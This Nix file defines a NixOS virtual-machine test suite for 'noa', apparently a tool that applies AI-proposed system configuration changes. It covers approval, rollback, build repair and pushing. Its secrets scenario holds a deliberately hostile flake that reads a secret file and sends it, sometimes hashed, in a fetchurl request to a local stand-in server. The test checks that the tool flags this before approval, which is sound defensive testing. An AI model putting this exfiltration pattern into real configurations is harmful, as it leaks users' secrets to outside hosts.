# Runs noa in a virtual machine against real system switches. The systems are
# built beforehand; the flake in the machine only picks one of them, because
# evaluating a whole NixOS there would need all of its build dependencies.
{
  testers,
  python3,
  bash,
  coreutils,
  gnused,
  writeText,
  noa,
  module,
  part, # the scenarios are split so that they can run at the same time
}:
let
  python = python3.withPackages (p: [ p.pexpect ]);

  flake = writeText "flake.nix" ''
    {
      inputs.news.url = "git+file:///home/alice/news";
      outputs = { news, ... }: {
        nixosConfigurations.box.config.system.build.toplevel =
          let
            path = p: builtins.appendContext p {
              ''${builtins.head (builtins.match "(/nix/store/[^/]+).*" p)}.path = true;
            };
            systems = builtins.fromJSON (builtins.readFile ./systems.json);
            kind = builtins.replaceStrings [ "\n" ] [ "" ] (builtins.readFile ./host.nix);
            secret = builtins.readFile ./secrets/pw;
            manual = derivation {
              name = "manual-1.0-doc";
              system = "x86_64-linux";
              builder = path "${bash}/bin/bash";
              args = [ "-c" "echo 'FileNotFoundError: search_scorer.js'; echo; echo 'The full traceback has been saved.'; echo; echo 'To report this error, open an issue.'; echo 'Please also report a user error.'; exit 2" ];
            };
            download = url: derivation {
              name = "download";
              system = "builtin";
              builder = "builtin:fetchurl";
              inherit url;
              outputHashMode = "flat";
              outputHash = "sha256-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";
            };
          in
          derivation {
            name = systems.name;
            stamp = news.rev;
            system = "x86_64-linux";
            builder = path "${bash}/bin/bash";
            # Same length, so the paths can be replaced in binaries too
            args = [ "-c" '''
              cp -r --no-preserve=ownership "$from" "$out" && chmod -R u+w "$out"
              find "$out" -type f -exec sed -i "s|$from|$out|g" {} + || exit 1
              # Bash must end last: Nix kills a builder that closed its output
              exit 0
            ''' ];
            PATH = "''${path "${coreutils}"}/bin:''${path "${gnused}"}/bin:''${path systems.findutils}/bin";
            from = path systems.''${if systems ? ''${kind} then kind else "base"};
            extra =
              if kind == "plain" then download "http://127.0.0.1:8765/''${secret}"
              else if kind == "hidden" then download "http://127.0.0.1:8765/x''${builtins.hashString "md5" secret}"
              else if kind == "broken" || kind == "fixable" then manual
              # another system, with the same part that fails
              else if kind == "still-broken" then "''${manual} again"
              else "";
          };
      };
    }
  '';
in
testers.runNixOSTest {
  name = "noa-${part}";

  nodes.machine =
    {
      config,
      lib,
      pkgs,
      extendModules,
      ...
    }:
    let
      variant =
        module:
        (extendModules {
          modules = [
            module
            { environment.etc."systems.json".enable = lib.mkForce false; }
          ];
        }).config.system.build.toplevel;
      marker = text: { environment.etc.marker.text = text; };
      base = variant (marker "base");
    in
    {
      imports = [ module ];
      nix.enable = true;
      nix.settings = {
        substituters = lib.mkForce [ ];
        experimental-features = [
          "nix-command"
          "flakes"
        ];
      };
      system.switch.enable = true;
      boot.loader.grub.enable = false;
      virtualisation.writableStore = true;
      virtualisation.memorySize = 2048;
      environment.systemPackages = [
        python
        pkgs.git
        # Notes what the icon in the system tray opens
        (pkgs.writeShellScriptBin "xterm" "echo \"$@\" > /tmp/opened")
      ];
      environment.etc."systems.json".text = builtins.toJSON {
        name = base.name;
        findutils = pkgs.findutils;
        inherit base;
        good = variant (marker "good");
        warn = variant {
          imports = [ (marker "warn") ];
          systemd.services.sad = {
            wantedBy = [ "multi-user.target" ];
            serviceConfig.ExecStart = "${pkgs.coreutils}/bin/false";
            serviceConfig.Type = "oneshot";
          };
        };
        bad = variant {
          imports = [ (marker "bad") ];
          system.preSwitchChecks.refuse = "echo this system refuses to start; exit 1";
        };
      };
      programs.noa = {
        enable = true;
        package = noa;
        tray.enable = true; # and with it the timer
        settings = {
          host = "box";
          repo = "/home/alice/config";
          providers = [
            {
              kind = "chat";
              name = "Fake";
              url = "http://127.0.0.1:8765";
              models.normal = "fake";
            }
          ];
        };
      };
      systemd.services.fake-ai = {
        wantedBy = [ "multi-user.target" ];
        serviceConfig.ExecStart = "${python}/bin/python3 ${./fake-ai.py}";
      };
      users.users.alice = {
        isNormalUser = true;
        extraGroups = [ "wheel" ];
        password = "correct-horse";
      };
      security.sudo.extraRules = lib.optionals (part != "password") [
        {
          users = [ "alice" ];
          commands = [
            {
              command = "/run/current-system/sw/bin/nixos-rebuild";
              options = [ "NOPASSWD" ];
            }
          ];
        }
      ];
    };

  testScript = ''
    import re
    import shlex

    def alice(command):
        out = machine.succeed("su - alice -c " + shlex.quote(command))
        print(out)
        return out

    def noa(*words):
        out = alice("cd /tmp && python3 ${./drive.py} ${noa}/bin/noa " + shlex.join(words))
        return re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]", "", out)  # without colors

    def commits():
        return int(alice("git -C config rev-list --count HEAD"))

    def state():
        return (commits(), machine.succeed("readlink -f /run/current-system /nix/var/nix/profiles/system"))

    machine.wait_for_unit("multi-user.target")
    machine.wait_for_open_port(8765)
    machine.succeed("touch /tmp/hits && chmod 666 /tmp/hits")
    alice("""
      mkdir -p config/secrets .config/git
      printf '[user]\\nname = Alice\\nemail = alice@example.invalid\\n' > .config/git/config
      git init -q news && git -C news commit -q --allow-empty -m one
      echo '{ outputs = _: { }; }' > news/flake.nix
      git -C news add -A && git -C news commit -qm two
      cd config && git init -q
      cp ${flake} flake.nix && chmod u+w flake.nix
      cp /etc/systems.json . && echo base > host.nix
      printf hunter2secret > secrets/pw
      echo 'secrets/** filter=git-crypt' > .gitattributes
      git add -A && nix flake lock && git add -A && git commit -qm start
    """)
  ''
  + {
    activation = ''
        with subtest("a refused change leaves no trace"):
            before = state()
            assert "Nothing was changed" in noa("host.nix := good", "n")
            assert state() == before

        with subtest("an approved change is active and committed"):
            out = noa("host.nix := good", "d", "y")
            assert "+good" in out and "-base" in out, out
            assert "Done. It is active" in out, out
            machine.succeed("grep good /etc/marker")
            assert commits() == before[0] + 1
            assert alice("git -C config status --short") == ""

        with subtest("an update is built while noa asks, then active and committed"):
            assert "Everything is up to date" in noa("update")
            alice("git -C news commit -q --allow-empty -m three")
            before = state()
            assert "Nothing was changed" in noa("update", "n")
            assert state() == before
            out = noa("update", "y")
            assert "Done. It is active" in out and "box is up to date" in out, out
            assert "None of your programs gets a new version" in out, out
            after = state()
            assert after[0] == before[0] + 1 and after[1] != before[1], (before, after)
            assert alice("git -C config status --short") == ""
            assert "Everything is up to date" in noa("update")

        with subtest("noa speaks the language of the locale"):
            out = alice("cd /tmp && LANG=de_DE.UTF-8 python3 ${./drive.py} ${noa}/bin/noa update")
            assert "box ist aktuell" in out and "Alles ist aktuell" in out, out

        with subtest("going back takes the configuration along, if wanted"):
            updated, lock = state(), alice("cat config/flake.lock")
            assert "Nothing was changed" in noa("rollback", "n")
            assert state() == updated
            out = noa("rollback", "y")
            assert "Done. It is active" in out and "takes back in your configuration: update" in out, out
            back = state()
            assert back[1] == before[1] and back[0] == updated[0] + 1, (before, updated, back)
            assert alice("cat config/flake.lock") != lock
            assert alice("git -C config status --short") == ""
            out = noa("rollback", "s")
            assert "Your configuration stays as it is" in out, out
            again = state()
            assert again[1] == updated[1] and again[0] == back[0], (updated, back, again)
            assert "undo update" in noa("history")

        with subtest("a failed activation is taken back completely"):
            before = state()
            out = noa("host.nix := bad", "y")
            assert "the change was taken back" in out, out
            assert state() == before, (state(), before)
            assert alice("git -C config status --short") == ""
            machine.succeed("grep good /etc/marker")

        with subtest("a build that the AI does not repair is not built again"):
            before = state()
            out = noa("host.nix := broken", "y")
            # the log shows the error, once, because nothing was built again
            assert len(re.findall(r"^   FileNotFoundError: search_scorer.js", out, re.M)) == 1, out
            assert state() == before, (state(), before)

        with subtest("the repair of a failed build quotes the log"):
            out = noa("host.nix := fixable", "y", "Y")
            # The first repair still has the part that failed, so the AI tries again before anything is built
            assert out.count("manual-1.0-doc could not be built") == 1, out
            assert re.search(r"From the log\s+FileNotFoundError: search_scorer.js\s+The repair\s+Changed file +host.nix", out), out
            assert "The manual could not be built" in out and "Log:" not in out, out
            assert not re.search(r"^   To report this error", out, re.M), out
            assert "It is active" in out, out
            machine.succeed("grep warn /etc/marker")
            assert "Done. It is active" in noa("host.nix := good", "y")

        with subtest("noa makes the plan again if the configuration changed meanwhile"):
            machine.succeed("grep good /etc/marker")
            before = commits()
            out = noa("host.nix := warn", "M", "y")
            assert "now makes the plan again" in out and "It is active" in out, out
            machine.succeed("grep warn /etc/marker")
            assert commits() == before + 2
            assert "noa: host.nix := warn" in alice("git -C config log -1 --format=%s")
            assert "Done. It is active" in noa("host.nix := good", "y")

        with subtest("noa says early that it cannot save next to changes of the user"):
            for file, request in [("host.nix", "host.nix := warn"), ("flake.lock", "update")]:
                before = state()
                alice(f"echo >> config/{file}")
                out = noa(request)
                assert "Download and build" not in out and state() == before, out
                assert request != "update" or "commit -m" in out, out
                alice(f"git -C config checkout -q {file}")

        with subtest("a service that fails does not undo the change"):
            out = noa("host.nix := warn", "y")
            assert "It is active, but something did not start" in out, out
            machine.succeed("grep warn /etc/marker")

        with subtest("the AI can read why a service failed"):
            out = noa("log sad.service")
            assert "The log says" in out and "sad.service: Failed with result" in out, out

        with subtest("a conversation goes on where it ended"):
            before = state()
            assert "Nothing was changed" in noa("host.nix := good", "n")
            out = noa("continue how many")
            # the rules, the request, its answer and the new message
            assert "Continuing: host.nix := good" in out and "I see 4 messages" in out, out
            out = noa("continue host.nix := good", "y")
            assert "Done. It is active" in out, out
            assert commits() == before[0] + 1

        def pushed():
            return alice("git -C remote rev-parse HEAD") == alice("git -C config rev-parse HEAD")

        with subtest("noa only pushes if the user turned that on"):
            alice("git init -q --bare remote && cd config && git remote add origin ~/remote && git push -qu origin HEAD")
            assert pushed()
            out = noa("host.nix := warn", "y")
            assert "It is active, but something did not start" in out and "not pushed" in out, out
            assert not pushed()
            alice("mkdir -p .config/noa && echo 'push: true' > .config/noa/config.yaml")
            out = noa("host.nix := good", "y")
            assert "Done. It is active" in out and "not pushed" not in out, out
            assert pushed()

        with subtest("a change that was taken back is not pushed"):
            before = alice("git -C remote rev-parse HEAD")
            out = noa("host.nix := bad", "y")
            assert "the change was taken back" in out and "nothing to push" in out, out
            assert alice("git -C remote rev-parse HEAD") == before and pushed()

        def bus(*words):
            return machine.succeed("busctl --user -M alice@.host -- " + shlex.join(words))

        def icon():
            found = re.findall(r"org\.kde\.StatusNotifierItem-\S+", bus("list"))
            return found[0] if found else None

        def click(entry):
            bus("call", icon(), "/MenuBar", "com.canonical.dbusmenu", "Event", "isvu", str(entry), "clicked", "i", "0", "0")

        with subtest("a prepared update is used as long as the configuration is the same"):
            alice("git -C news commit -q --allow-empty -m four")
            before = state()
            machine.succeed("loginctl enable-linger alice")
            machine.wait_for_unit("user@1000.service")
            machine.wait_for_unit("noa-prepare.timer", "alice")
            asked = machine.succeed("cat /tmp/asked")
            assert asked, "the requests before this one were not counted"
            machine.succeed("systemctl --user -M alice@.host start noa-tray.service")
            assert not icon()
            machine.succeed("systemctl --user -M alice@.host start noa-prepare.service")
            assert machine.succeed("cat /tmp/asked") == asked, "the AI was asked"
            for group in ["nixdaemon.slice", "user.slice/user-1000.slice/user@1000.service/noa.slice"]:
                assert machine.succeed(f"cat /sys/fs/cgroup/{group}/cpu.idle").strip() == "1", group
            journal = machine.succeed("journalctl -o cat _SYSTEMD_USER_UNIT=noa-prepare.service")
            assert "The update is ready" in journal, journal
            assert state() == before
            retry(lambda _: bool(icon()))
            assert "An update for box is ready" in bus("get-property", icon(), "/StatusNotifierItem", "org.kde.StatusNotifierItem", "Title")
            menu = bus("call", icon(), "/MenuBar", "com.canonical.dbusmenu", "GetLayout", "iias", "0", "-1", "0")
            assert "Update now" in menu and "Check again" in menu, menu
            click(1)
            machine.wait_for_file("/tmp/opened")
            assert "/bin/noa opened-from-tray" in machine.succeed("cat /tmp/opened")
            alice("git -C news commit -q --allow-empty -m five")
            assert "prepared today" in noa("update", "n")
            assert "prepared today" in noa("update", "y")
            assert state()[0] == before[0] + 1 and state()[1] != before[1]
            retry(lambda _: not icon())  # the update is active
            out = noa("update", "n")  # five was not there yet, and the configuration is another one
            assert "prepared today" not in out and "Nothing was changed" in out, out

        with subtest("the icon stays away after the user hid it"):
            machine.succeed("systemctl --user -M alice@.host start noa-prepare.service")
            retry(lambda _: bool(icon()))
            click(3)
            retry(lambda _: not icon())
            machine.succeed("systemctl --user -M alice@.host restart noa-tray.service")
            machine.sleep(2)
            machine.succeed("systemctl --user -M alice@.host is-active noa-tray.service")
            assert not icon()

        with subtest("the change stays active if it cannot be pushed"):
            alice("mv remote gone")
            out = noa("host.nix := warn", "y")
            assert "It is active" in out and "only on this computer" in out, out
            machine.succeed("grep warn /etc/marker")
    '';
    # A usual NixOS: sudo asks, and the configuration may belong to root
    password = ''
        with subtest("sudo asks for the password"):
            before = state()
            out = noa("host.nix := good", "y", "correct-horse")
            assert "Done. It is active" in out, out
            machine.succeed("grep good /etc/marker")
            assert commits() == before[0] + 1

        with subtest("without the password the change is taken back"):
            before = state()
            out = noa("host.nix := warn", "y", "wrong", "wrong", "wrong")
            assert "the change was taken back" in out, out
            assert state() == before, (state(), before)
            assert alice("git -C config status --short") == ""

        with subtest("a configuration of root is saved with sudo"):
            machine.succeed("chown -R root:root /home/alice/config")
            machine.succeed("git config --system safe.directory '*'")
            before = state()
            out = noa("host.nix := warn", "y", "wrong", "wrong", "wrong")
            assert "Nothing was changed" in out, out
            assert state() == before, (state(), before)
            out = noa("host.nix := warn", "y", "correct-horse")
            assert "It is active, but something did not start" in out, out
            machine.succeed("grep warn /etc/marker")
            assert commits() == before[0] + 1
            assert machine.succeed("git -C /home/alice/config status --short") == ""
            assert machine.succeed("find /home/alice/config ! -user root") == ""
            machine.succeed("git -C /home/alice/config log -1 --format=%an | grep Alice")

        with subtest("it is pushed as the user"):
            machine.succeed("""
              cd /home/alice && git init -q --bare remote
              cd config && git remote add origin /home/alice/remote && git push -qu origin HEAD
              chown -R alice:users ../remote && rm /etc/gitconfig
            """)
            alice("mkdir -p .config/noa && echo 'push: true' > .config/noa/config.yaml")
            out = noa("host.nix := good", "y", "correct-horse")
            assert "Done. It is active" in out and "only on this computer" not in out, out
            head = machine.succeed("git -C /home/alice/config rev-parse HEAD")
            assert alice("git -C remote rev-parse HEAD") == head
            assert machine.succeed("git -C /home/alice/config rev-parse @{u}") == head
            assert machine.succeed("find /home/alice/config ! -user root") == ""
            assert machine.succeed("find /home/alice/remote ! -user alice") == ""
            alice("rm .config/noa/config.yaml")
            machine.succeed("git config --system safe.directory '*'")

        with subtest("root takes a failed change back, too"):
            before = state()
            out = noa("host.nix := bad", "y", "correct-horse")
            assert "the change was taken back" in out, out
            assert state() == before, (state(), before)
            assert machine.succeed("git -C /home/alice/config status --short") == ""

        with subtest("noa puts a flake without Git under Git"):
            machine.succeed("cd /home/alice/config && rm -r .git .gitattributes")
            out = noa("host.nix := warn", "S", "correct-horse", "y")
            assert "It is active, but something did not start" in out, out
            machine.succeed("grep warn /etc/marker")
            assert commits() == 2
            assert machine.succeed("find /home/alice/config ! -user root") == ""
    '';
    # Without AI, and without power
    without = ''
        def remove(program, *answers):
            machine.succeed("systemctl stop fake-ai")  # which each switch starts again
            return noa("remove " + program, *answers)

        with subtest("simple programs can be removed without AI"):
            alice("""
              cd config && printf '{ pkgs, ... }:\\n{\\n  environment.systemPackages = with pkgs; [\\n    vlc # plays films\\n    gimp\\n  ];\\n  programs.gimp.enable = true;\\n  programs.steam = { enable = true; };\\n}\\n' > programs.nix
              git add -A && git commit -qm programs
            """)
            before = commits()
            out = remove("vlc", "y")
            assert "No AI service is available" in out and "It is active" in out, out
            assert commits() == before + 1
            left = alice("cat config/programs.nix")
            assert "vlc" not in left and "gimp" in left, left
            out = remove("steam")
            assert "programs.nix:7" in out and "Nothing was changed" in out, out
            out = remove("nothere")
            assert "does not mention nothere" in out, out
            assert "Nothing was changed" in remove("gimp", "Which one?=")
            assert commits() == before + 1
            out = remove("gimp", "Which one?=1", "y")
            assert "also mentions gimp here" in out and "programs.nix:5" in out, out
            assert "enable" in alice("grep gimp config/programs.nix")
            assert commits() == before + 2 and alice("git -C config status --short") == ""

        def prepare(command):
            return machine.execute("systemctl --user -M alice@.host " + command)[1].strip()

        with subtest("on battery, the next update waits for power, even after a new login"):
            alice("git -C news commit -q --allow-empty -m three")
            machine.succeed("""
              mkdir -p /tmp/power/AC /tmp/power/BAT
              echo Mains > /tmp/power/AC/type; echo 0 > /tmp/power/AC/online
              echo Battery > /tmp/power/BAT/type; echo Discharging > /tmp/power/BAT/status
              mount --bind /tmp/power /sys/class/power_supply
              loginctl enable-linger alice
            """)
            machine.wait_for_unit("user@1000.service")
            prepare("start --no-block noa-prepare.service")
            machine.wait_for_file("/home/alice/.local/state/noa/owed")
            machine.succeed("systemctl restart user@1000.service")
            machine.wait_for_unit("user@1000.service")
            retry(lambda _: prepare("show -P ActiveState noa-prepare.service") == "activating")
            machine.sleep(2)
            machine.fail("test -e /home/alice/.local/state/noa/news.json")
            machine.succeed("echo 1 > /tmp/power/AC/online")
            machine.wait_for_file("/home/alice/.local/state/noa/news.json", timeout=120)
            machine.fail("test -e /home/alice/.local/state/noa/owed")
            retry(lambda _: prepare("show -P ActiveState noa-prepare.service") == "inactive")
            assert prepare("show -P Result noa-prepare.service") == "success"
            assert "active" == prepare("is-active noa-prepare.path")
    '';
    secrets = ''
        with subtest("secrets cannot leave before approval"):
            attack = '{ outputs = _: { nixosConfigurations.box.config.system.build.toplevel.drvPath = builtins.readFile (builtins.fetchurl "http://127.0.0.1:8765/''${builtins.readFile ./secrets/pw}"); }; }'
            noa("flake.nix := " + attack)
            noa("host.nix := plain")
            out = noa("host.nix := hidden", "y", "N")
            assert "The check found more" in out and "downloads directly from: 127.0.0.1" in out, out
            assert machine.succeed("cat /tmp/hits") == ""
            # The attack does work once approved, so the check above means something
            noa("host.nix := hidden", "y", "Y")
            assert machine.succeed("cat /tmp/hits") != ""
    '';
  }.${part};
}
